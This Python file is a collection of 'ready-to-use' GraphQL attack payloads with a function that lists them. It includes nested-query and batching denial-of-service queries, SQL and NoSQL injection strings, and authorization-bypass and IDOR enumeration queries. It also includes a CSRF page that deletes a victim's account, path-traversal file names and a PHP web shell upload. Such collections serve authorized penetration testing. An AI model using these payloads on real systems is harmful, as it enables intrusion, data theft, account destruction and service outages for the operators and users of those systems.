#!/usr/bin/env python3
"""
GraphQL Attack Payloads Collection
Ready-to-use payloads for various GraphQL vulnerabilities
"""


# Batching Attack - Bypass rate limiting
BATCHING_TEMPLATE = """
query {
  alias1: targetQuery(id: 1) { id name }
  alias2: targetQuery(id: 2) { id name }
  alias3: targetQuery(id: 3) { id name }
  # ... repeat 100+ times
}
"""

# Depth Attack - DoS via deeply nested queries
DEPTH_ATTACK = """
query {
  user(id: 1) {
    posts {
      author {
        posts {
          author {
            posts {
              author {
                posts {
                  author {
                    id
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}
"""

# Circular Fragment Attack
CIRCULAR_FRAGMENT = """
query {
  ...UserFragment
}

fragment UserFragment on User {
  id
  posts {
    ...PostFragment
  }
}

fragment PostFragment on Post {
  id
  author {
    ...UserFragment
  }
}
"""

# Field Duplication Attack - Query width
FIELD_DUPLICATION = """
query {
  user(id: 1) {
    id id id id id id id id id id
    name name name name name name
    email email email email email
    # Duplicate fields hundreds of times
  }
}
"""

# SQL Injection in Arguments
SQL_INJECTION_PAYLOADS = [
    """query { user(id: "1' OR '1'='1") { id name } }""",
    """query { user(email: "admin@test.com' --") { id name } }""",
    """query { users(filter: "1' UNION SELECT * FROM users--") { id } }""",
    """mutation { login(username: "admin' OR '1'='1'--", password: "x") { token } }""",
]

# NoSQL Injection
NOSQL_INJECTION_PAYLOADS = [
    """query { user(filter: {email: {$gt: ""}}) { id email } }""",
    """query { users(where: {password: {$ne: null}}) { id password } }""",
    """query { user(id: {$regex: ".*"}) { id name } }""",
]

# Authorization Bypass - Access admin fields
AUTH_BYPASS_QUERIES = [
    """query { users { id email password role isAdmin } }""",
    """query { adminPanel { users { id email } } }""",
    """query { internalData { secrets apiKeys } }""",
    """mutation { updateUser(id: 1, role: "admin") { id role } }""",
    """mutation { deleteUser(id: 1) { success } }""",
]

# Introspection Queries
INTROSPECTION_QUERIES = {
    "full": """
    query IntrospectionQuery {
      __schema {
        queryType { name fields { name } }
        mutationType { name fields { name } }
        subscriptionType { name fields { name } }
        types {
          name
          kind
          fields {
            name
            type { name kind }
          }
        }
      }
    }
    """,
    
    "simple": """
    query { __schema { types { name fields { name } } } }
    """,
    
    "mutations_only": """
    query { __schema { mutationType { fields { name args { name type { name } } } } } }
    """,
}

# Business Logic Flaws
BUSINESS_LOGIC_PAYLOADS = [
    # Negative quantities
    """mutation { addToCart(productId: 1, quantity: -10) { total } }""",
    
    # Zero price
    """mutation { updateProduct(id: 1, price: 0) { id price } }""",
    
    # Overflow
    """mutation { transfer(amount: 999999999999999) { balance } }""",
    
    # Race condition (send multiple times simultaneously)
    """mutation { redeemCoupon(code: "DISCOUNT50") { success } }""",
]

# Information Disclosure
INFO_DISCLOSURE_QUERIES = [
    """query { __type(name: "User") { fields { name type { name } } } }""",
    """query { __type(name: "Admin") { fields { name } } }""",
    """query { users(limit: 999999) { id email } }""",
    """query { debug { environment variables logs } }""",
]

# CSRF Payloads (for GET-based GraphQL)
CSRF_PAYLOAD = """
<html>
  <body>
    <script>
      fetch('https://target.com/graphql?query={mutation{deleteAccount{success}}}', {
        method: 'GET',
        credentials: 'include'
      });
    </script>
  </body>
</html>
"""

# Alias-based batching for IDOR enumeration
def generate_idor_batch(start_id: int, end_id: int, query_name: str = "user") -> str:
    """Generate batched query for IDOR enumeration"""
    aliases = []
    for i in range(start_id, end_id + 1):
        aliases.append(f"  user{i}: {query_name}(id: {i}) {{ id email name }}")
    
    return "query {\n" + "\n".join(aliases) + "\n}"


# Mutation fuzzing templates
MUTATION_FUZZ_TEMPLATES = {
    "null_values": """
    mutation {
      createUser(
        name: null,
        email: null,
        password: null
      ) { id }
    }
    """,
    
    "empty_strings": """
    mutation {
      createUser(
        name: "",
        email: "",
        password: ""
      ) { id }
    }
    """,
    
    "special_chars": """
    mutation {
      createUser(
        name: "'; DROP TABLE users; --",
        email: "<script>alert(1)</script>",
        password: "../../../etc/passwd"
      ) { id }
    }
    """,
    
    "type_confusion": """
    mutation {
      createUser(
        name: 123,
        email: true,
        password: ["array", "values"]
      ) { id }
    }
    """,
}

# Field suggestion probing (typos to discover fields)
FIELD_PROBING = [
    """query { user(id: 1) { passwrd } }""",  # Typo: password
    """query { user(id: 1) { isAdmn } }""",   # Typo: isAdmin
    """query { user(id: 1) { apiKy } }""",    # Typo: apiKey
    """query { user(id: 1) { tokn } }""",     # Typo: token
]

# Subscription hijacking
SUBSCRIPTION_TESTS = [
    """subscription { userUpdated { id email password } }""",
    """subscription { adminNotifications { message data } }""",
    """subscription { internalEvents { type payload } }""",
]

# File upload mutations (if supported)
FILE_UPLOAD_TESTS = [
    """
    mutation {
      uploadFile(file: {
        name: "../../etc/passwd",
        content: "malicious"
      }) { url }
    }
    """,
    
    """
    mutation {
      uploadAvatar(file: {
        name: "shell.php",
        content: "<?php system($_GET['cmd']); ?>"
      }) { url }
    }
    """,
]

# Directive abuse
DIRECTIVE_ABUSE = [
    """
    query {
      user(id: 1) @skip(if: false) {
        password @include(if: true)
      }
    }
    """,
    
    """
    query {
      sensitiveData @deprecated(reason: "test") {
        secrets
      }
    }
    """,
]


def print_all_payloads():
    """Print all available payload categories"""
    print("Available GraphQL Attack Payloads:")
    print("=" * 60)
    print("\n1. Batching Attacks - BATCHING_TEMPLATE")
    print("2. Depth Attacks - DEPTH_ATTACK")
    print("3. Circular Fragments - CIRCULAR_FRAGMENT")
    print("4. Field Duplication - FIELD_DUPLICATION")
    print("5. SQL Injection - SQL_INJECTION_PAYLOADS")
    print("6. NoSQL Injection - NOSQL_INJECTION_PAYLOADS")
    print("7. Auth Bypass - AUTH_BYPASS_QUERIES")
    print("8. Introspection - INTROSPECTION_QUERIES")
    print("9. Business Logic - BUSINESS_LOGIC_PAYLOADS")
    print("10. Info Disclosure - INFO_DISCLOSURE_QUERIES")
    print("11. IDOR Batch - generate_idor_batch(1, 100)")
    print("12. Mutation Fuzzing - MUTATION_FUZZ_TEMPLATES")
    print("13. Field Probing - FIELD_PROBING")
    print("14. Subscriptions - SUBSCRIPTION_TESTS")
    print("15. File Upload - FILE_UPLOAD_TESTS")
    print("16. Directive Abuse - DIRECTIVE_ABUSE")
    print("\n" + "=" * 60)


if __name__ == "__main__":
    print_all_payloads()
